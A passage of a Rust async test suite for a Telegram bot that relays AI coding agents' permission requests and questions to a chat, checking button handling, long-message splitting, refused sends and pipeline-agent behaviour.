        assert_eq!((&closed["text"], &closed["entities"]), (&json!(format!("{}{typed}\n\n{}", head(), st().messengers.decided.allow)), &Value::Null));
    })
    .await;
}

/// offers only Deny, and says why, when the change itself was not given
#[tokio::test(start_paused = true)]
async fn offers_only_deny_when_the_change_was_not_given() {
    local(async {
        let rig = waiting_for(permission(json!({ "tool": "Write", "cause": "Outside the folder." })), Some(("notes.md", false))).await;
        tick(&rig).await;
        let request = rig.fake.got()[0].clone();
        let words = &st().messengers;
        assert_eq!(request.body["text"], format!("{}\n\nOutside the folder.\n\n{}", (words.permission)("JD", "Write", "notes.md"), words.change_not_given));
        assert_eq!(keyboard(&request).iter().map(|(said, _)| said.as_str()).collect::<Vec<_>>(), [words.deny]);
        press(&rig, &decision(&rig, "deny"), request.id).await;
        assert_eq!(rig.done(), ["answer s1 r1 deny"]);
    })
    .await;
}

// Telegram does not check that a press carries the data of one of the message's buttons
/// refuses a press that asks for what no button offered
#[tokio::test(start_paused = true)]
async fn refuses_a_press_no_button_offered() {
    local(async {
        let rig = waiting_for(permission(json!({ "tool": "Write" })), Some(("notes.md", false))).await;
        tick(&rig).await;
        let request = rig.fake.got()[0].clone();
        let deny = decision(&rig, "deny");
        press(&rig, &deny.replace(":deny", ":allow"), request.id).await;
        assert_eq!(toasts(&rig)[0], st().messengers.expired);
        assert!(rig.done().is_empty());
        press(&rig, &deny, request.id).await;
        assert_eq!(rig.done(), ["answer s1 r1 deny"]);
    })
    .await;
}

/// ticks the options of a question that takes several, and answers with its last button
#[tokio::test(start_paused = true)]
async fn ticks_the_options_of_a_question_that_takes_several() {
    local(async {
        let mut several = question("Which?", &["Docs", "Tests"]);
        several["multiSelect"] = json!(true);
        let rig = asking(&[several]).await;
        tick(&rig).await;
        let asked = rig.fake.got()[0].clone();
        let ticks = || rig.fake.sent("editMessageReplyMarkup").iter().map(|call| buttons_of(&call.body)).collect::<Vec<_>>();
        // nothing picked yet: the send button says so
        press(&rig, &button(&asked, 2, 0), asked.id).await;
        assert_eq!(toasts(&rig)[0], st().messengers.pick_one);
        press(&rig, &button(&asked, 0, 0), asked.id).await;
        assert_eq!(ticks()[0].iter().map(|(said, _)| said.as_str()).collect::<Vec<_>>(), ["✓ Docs", "Tests", st().messengers.send]);
        press(&rig, &ticks()[0][1].1, asked.id).await;
        press(&rig, &ticks()[1][2].1, asked.id).await;
        assert_eq!(rig.done(), [replied(json!({ "Which?": "Docs, Tests" }))]);
    })
    .await;
}

/// closes a request of ${length} characters answered ${decision}, on its last message only
#[tokio::test(start_paused = true)]
async fn closes_a_request_on_its_last_message_only() {
    local(async {
        for length in [9000, 4096] {
            for answer in ["allow", "deny", "always", "elsewhere"] {
                let rig = waiting(&input(length)).await;
                tick(&rig).await;
                let last = rig.fake.got().pop().unwrap();
                let decided = &st().messengers.decided;
                let outcome = match answer {
                    "allow" => decided.allow,
                    "deny" => decided.deny,
                    "always" => decided.always,
                    _ => st().messengers.answered_elsewhere,
                };
                let data = if answer == "elsewhere" { String::new() } else { decision(&rig, answer) };
                forget_calls(&rig);
                if answer == "elsewhere" {
                    set_waits(&rig, Vec::new());
                    tick(&rig).await;
                } else {
                    press(&rig, &data, last.id).await;
                }
                let done: Vec<String> = if answer == "elsewhere" { Vec::new() } else { vec![format!("answer s1 r1 {answer}")] };
                assert_eq!(rig.done(), done);
                if length == 9000 {
                    let closed: Vec<(Value, Value, Value)> =
                        edited(&rig).into_iter().map(|body| (body["message_id"].clone(), body["text"].clone(), body["reply_markup"].clone())).collect();
                    assert_eq!(closed, [(json!(last.id), json!(format!("{}\n\n{outcome}", last.body["text"].as_str().unwrap())), Value::Null)]);
                    assert!(rig.fake.texts().is_empty());
                } else {
                    until(|| rig.fake.texts().len() == 1).await;
                    let markup: Vec<Value> = rig.fake.sent("editMessageReplyMarkup").into_iter().map(|call| call.body).collect();
                    assert_eq!(markup, [json!({ "chat_id": 42, "message_id": last.id, "reply_markup": { "inline_keyboard": [] } })]);
                    let under = rig.fake.sent("sendMessage")[0].body.clone();
                    assert_eq!((&under["text"], &under["reply_parameters"]), (&json!(outcome), &json!({ "message_id": last.id, "allow_sending_without_reply": true })));
                    assert!(edited(&rig).is_empty());
                }
            }
        }
    })
    .await;
}

/// offers no Allow when the message ${refused} is refused, and says once to answer in Snowkite
#[tokio::test(start_paused = true)]
async fn offers_no_allow_when_a_piece_is_refused() {
    local(async {
        for (refused, sent) in [("2/3", 3), ("3/3", 4)] {
            let rig = waiting(&long(9000, "w")).await;
            rig.fake.refuse.set(Some(if refused == "2/3" { |said| said.starts_with("2/3") } else { |said| said.starts_with("3/3") }));
            tick(&rig).await;
            let notice = format!("{}\n\n{}", title(), st().messengers.not_whole);
            assert_eq!(rig.fake.texts().len(), sent, "{:?}", numbers(&rig.fake.texts()));
            assert_eq!(rig.fake.texts().pop(), Some(notice.clone()));
            assert!(buttoned(&rig.fake).is_empty());
            // should Telegram have got refused buttons all the same, they answer nothing
            for dead in rig.fake.sent("sendMessage").into_iter().filter(|call| !call.body["reply_markup"].is_null()) {
                press(&rig, &button(&dead, 0, 0), dead.id).await;
            }
            for _ in 0..10 {
                tick(&rig).await;
            }
            assert_eq!(rig.fake.texts().len(), sent, "nothing more is sent");
            assert!(rig.done().is_empty());
            set_waits(&rig, Vec::new());
            tick(&rig).await;
            let closed: Vec<(Value, Value)> = edited(&rig).into_iter().map(|body| (body["message_id"].clone(), body["text"].clone())).collect();
            assert_eq!(closed, [(json!(rig.fake.got().last().unwrap().id), json!(format!("{notice}\n\n{}", st().messengers.answered_elsewhere)))]);
        }
    })
    .await;
}

/// starts again on the next tick when Telegram does not even take the notice
#[tokio::test(start_paused = true)]
async fn starts_again_when_telegram_does_not_take_the_notice() {
    local(async {
        let rig = waiting(&long(9000, "w")).await;
        rig.fake.refuse.set(Some(|said| said.starts_with("2/3") || said.contains(st().messengers.not_whole)));
        tick(&rig).await;
        assert_eq!(rig.fake.texts().len(), 3);
        rig.fake.refuse.set(None);
        forget_calls(&rig);
        tick(&rig).await;
        assert_eq!(numbers(&rig.fake.texts()), ["1/3", "2/3", "3/3"]);
        press(&rig, &decision(&rig, "allow"), rig.fake.got().last().unwrap().id).await;
        assert_eq!(rig.done(), ["answer s1 r1 allow"]);
    })
    .await;
}

/// keeps two requests asked at once and a notify between them apart, each with its buttons under its last
#[tokio::test(start_paused = true)]
async fn keeps_two_requests_and_a_notify_apart() {
    local(async {
        let rig = rig();
        let ask = |id: &str| session(id, id, json!({ "state": "perm", "permissions": [permission(json!({ "requestId": format!("r-{id}"), "detail": long(9000, &id[..1]) }))] }));
        *rig.host.sessions.borrow_mut() = vec![ask("one"), ask("two")];
        rig.link(true).await;
        let ticked = ticking(&rig).await;
        rig.bots.notify(&rig.id(), None, "between").await.unwrap();
        ticked.await.unwrap();
        let texts = rig.fake.texts();
        assert_eq!(numbers(&texts), ["1/3", "2/3", "3/3", "between", "1/3", "2/3", "3/3"]);
        let request = |id: &str| format!("{}\n{}", (st().messengers.permission)(id, "Bash", ""), long(9000, &id[..1]));
        assert_eq!([joined(&texts[..3]), joined(&texts[4..])], [request("one"), request("two")]);
        let ids: Vec<i64> = rig.fake.got().iter().map(|call| call.id).collect();
        assert_eq!(buttoned(&rig.fake).iter().map(|call| call.id).collect::<Vec<_>>(), [ids[2], ids[6]]);
    })
    .await;
}

/// sends a very long request as a file, the buttons under a message after it
#[tokio::test(start_paused = true)]
async fn sends_a_very_long_request_as_a_file() {
    local(async {
        let whole = input(40_000);
        let rig = waiting(&whole).await;
        tick(&rig).await;
        assert_eq!(rig.fake.calls.borrow().iter().map(|call| call.method.clone()).collect::<Vec<_>>(), ["sendText", "sendMessage"]);
        let file = rig.fake.sent("sendText")[0].body.clone();
        assert_eq!((&file["name"], &file["content"]), (&json!("request.txt"), &json!(format!("{}{whole}", head()))));
        let summary = rig.fake.got()[0].clone();
        assert_eq!(summary.body["text"], format!("{}\n\n{}", title(), st().messengers.in_file_above));
        press(&rig, &decision(&rig, "allow"), summary.id).await;
        assert_eq!(rig.done(), ["answer s1 r1 allow"]);
        assert_eq!(edited(&rig)[0]["text"], format!("{}\n\n{}", summary.body["text"].as_str().unwrap(), st().messengers.decided.allow));
    })
    .await;
}

/// keeps the buttons good after a press under another of its messages
#[tokio::test(start_paused = true)]
async fn keeps_the_buttons_good_after_a_press_under_another_message() {
    local(async {
        let rig = waiting(&long(9000, "w")).await;
        tick(&rig).await;
        let got = rig.fake.got();
        let allow = decision(&rig, "allow");
        press(&rig, &allow, got[0].id).await;
        assert_eq!(toasts(&rig)[0], st().messengers.expired);
        assert!(rig.done().is_empty());
        press(&rig, &allow, got[2].id).await;
        assert_eq!(rig.done(), ["answer s1 r1 allow"]);
    })
    .await;
}

/// passes the words replied to a question Telegram did not take whole to its session
#[tokio::test(start_paused = true)]
async fn passes_the_reply_to_a_question_not_taken_whole_to_its_session() {
    local(async {
        let rig = asking(&[question(&long(9000, "w"), &["Yes", "No"])]).await;
        rig.fake.refuse.set(Some(|said| said.starts_with("2/3")));
        tick(&rig).await;
        rig.fake.reply("neither", rig.fake.got()[0].id);
        until(|| !rig.done().is_empty()).await;
        assert_eq!(rig.done(), ["send s1 neither "]);
    })
    .await;
}

/// passes a reply to what was decided, when it came under a full message, to the session
#[tokio::test(start_paused = true)]
async fn passes_a_reply_to_what_was_decided_to_the_session() {
    local(async {
        let rig = waiting(&input(4096)).await;
        tick(&rig).await;
        press(&rig, &decision(&rig, "allow"), rig.fake.got()[0].id).await;
        until(|| rig.fake.got().len() == 2).await;
        rig.fake.reply("and then?", rig.fake.got()[1].id);
        until(|| rig.done().len() == 2).await;
        assert_eq!(rig.done()[1], "send s1 and then? ");
    })
    .await;
}

/// says nothing of an old request to a chat linked since
#[tokio::test(start_paused = true)]
async fn says_nothing_of_an_old_request_to_a_chat_linked_since() {
    local(async {
        let rig = waiting(&input(4096)).await;
        tick(&rig).await;
        rig.bots.relink(&rig.id());
        rig.fake.message(&format!("/start {}", rig.code()), json!({ "chat": { "id": 43, "type": "private" } }));
        until(|| rig.linked() && rig.fake.got().len() == 2).await;
        set_waits(&rig, Vec::new());
        tick(&rig).await;
        tokio::time::sleep(Duration::from_millis(20)).await;
        assert_eq!(rig.fake.got().len(), 2, "the request and the welcome, no more");
        assert!(edited(&rig).iter().all(|body| body["chat_id"] == 42));
    })
    .await;
}

/// answers nothing of a request answered in Snowkite while its messages were going: ${meanwhile} closes it
#[tokio::test(start_paused = true)]
async fn answers_nothing_of_a_request_answered_while_its_messages_were_going() {
    local(async {
        for by_tick in [true, false] {
            let rig = waiting(&long(9000, "w")).await;
            let ticked = ticking(&rig).await;
            set_waits(&rig, Vec::new());
            ticked.await.unwrap();
            let last = rig.fake.got().pop().unwrap();
            if by_tick {
                tick(&rig).await;
            } else {
                rig.fake.press(&decision(&rig, "allow"), last.id);
            }
            until(|| edited(&rig).len() == 1).await;
            let words = &st().messengers;
            let outcome = if by_tick { words.answered_elsewhere } else { words.expired };
            assert_eq!(edited(&rig)[0]["message_id"], last.id);
            assert_eq!(edited(&rig)[0]["text"], format!("{}\n\n{outcome}", last.body["text"].as_str().unwrap()));
            assert!(rig.done().is_empty());
        }
    })
    .await;
}

/// sends a long question in messages, its options under the last, and takes a reply to its first as the answer
#[tokio::test(start_paused = true)]
async fn takes_a_reply_to_the_first_message_of_a_long_question() {
    local(async {
        let said = long(9000, "w");
        let rig = asking(&[question(&said, &["Yes", "No"])]).await;
        tick(&rig).await;
        let words = &st().messengers;
        assert_eq!(joined(&rig.fake.texts()), format!("{}\n\n{}", (words.question)("JD", &said), words.or_reply));
        assert_eq!(buttoned(&rig.fake).iter().map(|call| call.id).collect::<Vec<_>>(), [rig.fake.got().last().unwrap().id]);
        rig.fake.reply("neither", rig.fake.got()[0].id);
        until(|| !rig.done().is_empty()).await;
        assert_eq!(rig.done(), [replied(json!({ said.clone(): "neither" }))]);
    })
    .await;
}

/// keeps the words replied to a question while its messages were going until they are all there${refused ? ', and passes them to its session when one is refused' : ''}
#[tokio::test(start_paused = true)]
async fn keeps_the_words_replied_while_a_question_was_going() {
    local(async {
        for refused in [false, true] {
            let rig = asking(&[question(&long(9000, "w"), &["Yes", "No"]), question("Second?", &["Yes", "No"])]).await;
            if refused {
                rig.fake.refuse.set(Some(|said| said.starts_with("3/3")));
            }
            let ticked = ticking(&rig).await;
            rig.fake.reply("early", rig.fake.got()[0].id);
            ticked.await.unwrap();
            if refused {
                until(|| !rig.done().is_empty()).await;
                assert_eq!(rig.done(), ["send s1 early "]);
            } else {
                until(|| buttoned(&rig.fake).len() == 2).await;
                assert_eq!(
                    edited(&rig).iter().map(|body| body["message_id"].clone()).collect::<Vec<_>>(),
                    [json!(rig.fake.got()[2].id)],
                    "the last message of the first question is closed"
                );
                let words = &st().messengers;
                assert_eq!(rig.fake.texts().pop(), Some(format!("{}\n\n{}", (words.question)("JD", "Second?"), words.or_reply)));
            }
        }
    })
    .await;
}

/// lists the options too long for a button whole and numbered, and numbers the buttons
#[tokio::test(start_paused = true)]
async fn lists_the_options_too_long_for_a_button() {
    local(async {
        let too_long = "Rewrite the importer so that it reads the file line by line and never holds it whole";
        let rig = asking(&[question("How?", &[too_long, "No"])]).await;
        tick(&rig).await;
        let words = &st().messengers;
        assert_eq!(rig.fake.texts(), [format!("{}\n\n1. {too_long}\n2. No\n\n{}", (words.question)("JD", "How?"), words.or_reply)]);
        let buttons: Vec<String> = keyboard(&rig.fake.got()[0]).into_iter().map(|(said, _)| said).collect();
        assert_eq!(buttons, [text::slice(&format!("1. {too_long}"), 0, Some(60)), "2. No".to_owned()]);
    })
    .await;
}

/// asks the next question in the same message, where a button of the one before answers nothing
#[tokio::test(start_paused = true)]
async fn asks_the_next_question_in_the_same_message() {
    local(async {
        let rig = asking(&[question("First?", &["Yes", "No"]), question("Second?", &["Yes", "No"])]).await;
        tick(&rig).await;
        let asked = rig.fake.got()[0].clone();
        let first = button(&asked, 0, 0);
        press(&rig, &first, asked.id).await;
        assert_eq!(edited(&rig)[0]["message_id"], asked.id);
        press(&rig, &first, asked.id).await;
        assert_eq!(toasts(&rig)[1], st().messengers.expired);
        assert!(rig.done().is_empty());
        press(&rig, &buttons_of(&edited(&rig)[0])[1].1, asked.id).await;
        assert_eq!(rig.done(), [replied(json!({ "First?": "Yes", "Second?": "No" }))]);
    })
    .await;
}

/// asks the next question anew when the message of the one before ${name}
#[tokio::test(start_paused = true)]
async fn asks_the_next_question_anew() {
    local(async {
        for (first, next) in [(long(9000, "w"), "Second?".to_owned()), ("First?".to_owned(), long(5000, "n"))] {
            let rig = asking(&[question(&first, &["Yes", "No"]), question(&next, &["Yes", "No"])]).await;
            tick(&rig).await;
            let before = rig.fake.got().pop().unwrap();
            forget_calls(&rig);
            press(&rig, &button(&before, 0, 0), before.id).await;
            until(|| buttoned(&rig.fake).len() == 1).await;
            let words = &st().messengers;
            assert_eq!(joined(&rig.fake.texts()), format!("{}\n\n{}", (words.question)("JD", &next), words.or_reply));
            let closed: Vec<(Value, Value)> = edited(&rig).into_iter().map(|body| (body["message_id"].clone(), body["text"].clone())).collect();
            assert_eq!(closed, [(json!(before.id), json!(format!("{}\n\n{}", before.body["text"].as_str().unwrap(), (words.answered)("Yes"))))]);
            let now = buttoned(&rig.fake)[0].clone();
            press(&rig, &button(&now, 1, 0), now.id).await;
            assert_eq!(rig.done(), [replied(json!({ first.clone(): "Yes", next.clone(): "No" }))]);
        }
    })
    .await;
}

/// keeps the question asked when its message cannot take the next one
#[tokio::test(start_paused = true)]
async fn keeps_the_question_asked_when_its_message_cannot_take_the_next() {
    local(async {
        let rig = asking(&[question("First?", &["Yes", "No"]), question("Second?", &["Yes", "No"])]).await;
        tick(&rig).await;
        let asked = rig.fake.got()[0].clone();
        rig.fake.failing.borrow_mut().push("editMessageText");
        press(&rig, &button(&asked, 0, 0), asked.id).await;
        assert_eq!(toasts(&rig)[0], "Bad Request: refused", "said, not lost");
        rig.fake.failing.borrow_mut().clear();
        press(&rig, &button(&asked, 1, 0), asked.id).await;
        press(&rig, &buttons_of(&edited(&rig)[1])[0].1, asked.id).await;
        assert_eq!(rig.done(), [replied(json!({ "First?": "No", "Second?": "Yes" }))]);
    })
    .await;
}

// ── what changed while a message was going ──────────────────────────────────

#[tokio::test(start_paused = true)]
async fn does_not_send_a_request_answered_while_an_earlier_one_was_going() {
    local(async {
        let rig = following(json!({ "state": "perm", "permissions": [command("r1", &long(9000, "a")), command("r2", "npm publish")] }), true).await;
        let ticked = ticking(&rig).await;
        set_waits(&rig, vec![command("r1", &long(9000, "a"))]);
        ticked.await.unwrap();
        assert!(!rig.fake.said("npm publish"));
    })
    .await;
}

// ── a pipeline's agents, which nobody follows ───────────────────────────────

/// An agent of a pipeline waiting for `wait`, `extra` on top.
fn pipeline_agent(wait: &PermissionPrompt, extra: Value) -> Value {
    let mut agent = json!({ "state": "perm", "permissions": [wait], "team": { "runId": "r", "teamId": "t", "name": "Docs team", "member": "lead" } });
    for (name, value) in extra.as_object().into_iter().flatten() {
        agent[name] = value.clone();
    }
    agent
}

async fn command_to(rig: &Rig, said: &str, answered: &str) {
    rig.fake.message(said, json!({}));
    until(|| rig.fake.said(answered)).await;
}

#[tokio::test(start_paused = true)]
async fn tells_what_a_pipeline_agent_waits_for_and_nothing_else_of_it() {
    local(async {
        let rig = following(pipeline_agent(&command("r1", "git push"), json!({})), false).await;
        rig.host.sessions.borrow_mut().push(session("s2", "Other", json!({ "state": "perm", "permissions": [command("r2", "npm publish")] })));
        tick(&rig).await;
        tick(&rig).await;
        assert_eq!(rig.fake.texts().len(), 1, "once, and nothing of the session outside a pipeline");
        let asked = message(&rig, "git push");
        assert_eq!(keyboard(&asked).len(), 2, "the buttons of a followed session: Allow and Deny");
        press(&rig, &decision(&rig, "allow"), asked.id).await;
        assert_eq!(rig.done(), ["answer s1 r1 allow"]);
        forget_calls(&rig);

        set_waits(&rig, Vec::new());
        log(&rig, json!({ "k": "files", "files": [{ "title": "notes.md", "path": "/work/notes.md", "stored": "0123456789abcdef/notes.md", "size": 1 }] }));
        turn(&rig).await;
        set_state(&rig, SessionState::Error);
        tick(&rig).await;
        assert!(rig.fake.got().is_empty() && rig.fake.sent("sendDocument").is_empty(), "not its turns, its files nor its errors: {:?}", rig.fake.calls.borrow().len());
    })
    .await;
}

#[tokio::test(start_paused = true)]
async fn closes_a_pipeline_agent_s_wait_in_every_chat_once_answered_in_snowkite() {
    local(async {
        let bot = |id: &str, chat: i64| json!({ "id": id, "name": "A", "token": TOKEN, "chatId": chat, "model": "" });
        let rig = rig_on(Some(&json!([bot("abcdef0123456789", 42), bot("abcdef012345678a", 43)]).to_string()));
        *rig.host.sessions.borrow_mut() = vec![jd(pipeline_agent(&command("r1", "git push"), json!({})))];
        tick(&rig).await;
        let mut chats: Vec<i64> = buttoned(&rig.fake).iter().filter_map(|call| call.body["chat_id"].as_i64()).collect();
        chats.sort_unstable();
        assert_eq!(chats, [42, 43]);
        set_waits(&rig, Vec::new());
        tick(&rig).await;
        let closed: Vec<bool> = edited(&rig).iter().map(|body| body["text"].as_str().unwrap().ends_with(st().messengers.answered_elsewhere)).collect();
        assert_eq!(closed, [true, true]);
    })
    .await;
}

#[tokio::test(start_paused = true)]
async fn answers_a_pipeline_agent_s_question_without_then_telling_its_turns() {
    local(async {
        let wait = questions(&[question("Which one?", &["This", "That"])]);
        let rig = following(pipeline_agent(&wait, json!({})), false).await;
        tick(&rig).await;
        let asked = message(&rig, "Which one?");
        press(&rig, &keyboard(&asked)[0].1, asked.id).await;
        assert_eq!(rig.done(), [replied(json!({ "Which one?": "This" }))]);
        forget_calls(&rig);
        set_waits(&rig, Vec::new());
        turn(&rig).await;
        assert!(rig.fake.got().is_empty(), "its end is not told: {:?}", rig.fake.texts());
    })
    .await;
}

#[tokio::test(start_paused = true)]
async fn takes_a_pipeline_lead_s_keys_from_the_chat() {
    local(async {
        let wait = permission(json!({ "secrets": ["ACME_KEY"], "detail": "to try acme" }));
        let rig = following(pipeline_agent(&wait, json!({})), false).await;
        tick(&rig).await;
        let asked = message(&rig, "ACME_KEY");
        rig.fake.reply("made-up-value", asked.id);
        until(|| !rig.host.given.borrow().is_empty()).await;
        assert_eq!(rig.host.given.borrow()[0].2, [("ACME_KEY".to_owned(), "made-up-value".to_owned())]);
        assert!(!rig.fake.said("made-up-value"), "a key is never repeated");
    })
    .await;
}

#[tokio::test(start_paused = true)]
async fn leaves_an_unfollowed_pipeline_agent_alone() {
    local(async {
        let rig = following(pipeline_agent(&command("r1", "git push"), json!({ "permissions": [] })), false).await;
        command_to(&rig, "/unfollow jd", &(st().messengers.unfollowed)("JD")).await;
        set_waits(&rig, vec![command("r1", "git push")]);
        tick(&rig).await;
        assert!(!rig.fake.said("git push"));
        command_to(&rig, "/follow jd", &(st().messengers.following)("JD")).await;
        tick(&rig).await;
        assert!(rig.fake.said("git push"));
    })
    .await;
}

#[tokio::test(start_paused = true)]
async fn leaves_to_the_claude_app_a_pipeline_agent_it_wrote_to_with_remote_control_on() {
    local(async {
        let rig = following(pipeline_agent(&command("r1", "git push"), json!({ "permissions": [], "remoteSession": "cse_1" })), false).await;
        tick(&rig).await;
        command_to(&rig, "/remote jd", &(st().messengers.remote_on)("JD")).await;
        // written to from the chat, as a reply to its mention does
        let key = format!("{}|s1", rig.id());
        rig.bots.state.borrow_mut().replied.insert(key);
        set_waits(&rig, vec![command("r1", "git push")]);
        tick(&rig).await;
        assert!(!rig.fake.said("git push"));
    })
    .await;
}

#[tokio::test(start_paused = true)]
async fn asks_nothing_of_an_unlinked_chat_about_a_pipeline_agent() {
    local(async {
        let rig = rig_on(Some(&json!([{ "id": "abcdef0123456789", "name": "A", "token": TOKEN, "model": "" }]).to_string()));
        *rig.host.sessions.borrow_mut() = vec![jd(pipeline_agent(&command("r1", "git push"), json!({})))];
        tick(&rig).await;
        assert!(rig.fake.got().is_empty());
    })
    .await;
}

#[tokio::test(start_paused = true)]
async fn leaves_to_the_claude_app_a_pipeline_agent_whose_question_it_answered_with_remote_control_on() {
    local(async {
        let wait = questions(&[question("Which one?", &["This", "That"])]);
        let rig = following(pipeline_agent(&wait, json!({ "remoteSession": "cse_1" })), false).await;
        tick(&rig).await;
        let asked = message(&rig, "Which one?");
        press(&rig, &keyboard(&asked)[0].1, asked.id).await;
        forget_calls(&rig);
        set_waits(&rig, vec![command("r2", "git push")]);
        tick(&rig).await;
        assert!(rig.fake.got().is_empty(), "answered with Remote Control on, yet asked again: {:?}", rig.fake.texts());
        // without Remote Control nobody else would tell it: heard again, its turns still not
        rig.host.sessions.borrow_mut()[0].remote_session = None;
        tick(&rig).await;
        assert!(rig.fake.said("git push"));
        forget_calls(&rig);
        set_waits(&rig, Vec::new());
        turn(&rig).await;
        assert!(rig.fake.got().is_empty(), "its end is not told: {:?}", rig.fake.texts());
    })
    .await;
}
